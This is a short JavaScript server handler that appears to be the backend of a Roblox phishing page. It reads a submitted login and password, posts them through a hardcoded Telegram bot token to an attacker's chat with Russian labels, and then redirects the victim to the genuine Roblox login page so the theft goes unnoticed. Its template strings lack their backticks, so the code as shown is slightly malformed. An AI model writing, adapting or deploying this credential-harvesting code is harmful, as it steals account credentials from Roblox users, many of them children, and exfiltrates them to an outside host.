export default async function handler(req, res) {
  if (req.method !== "POST") return res.status(405).end();

  let body = "";
  for await (const chunk of req) {
    body += chunk;
  }

  let data = {};
  try {
    data = JSON.parse(body);
  } catch (e) {
    return res.status(400).end();
  }

  const login = data.login || "";
  const pass = data.pass || "";
  const token = "9230994909:AAFSx0UMPhvCIKWgwcKkHfv0laKVQuSQX6U";
  const chat = "7342823304";

  await fetch(https://api.telegram.org/bot${token}/sendMessage, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: chat,
      text: 🔐 Roblox\nЛогин: ${login}\nПароль: ${pass}
    })
  });

  res.writeHead(302, { Location: "https://www.roblox.com/login" });
  res.end();
}
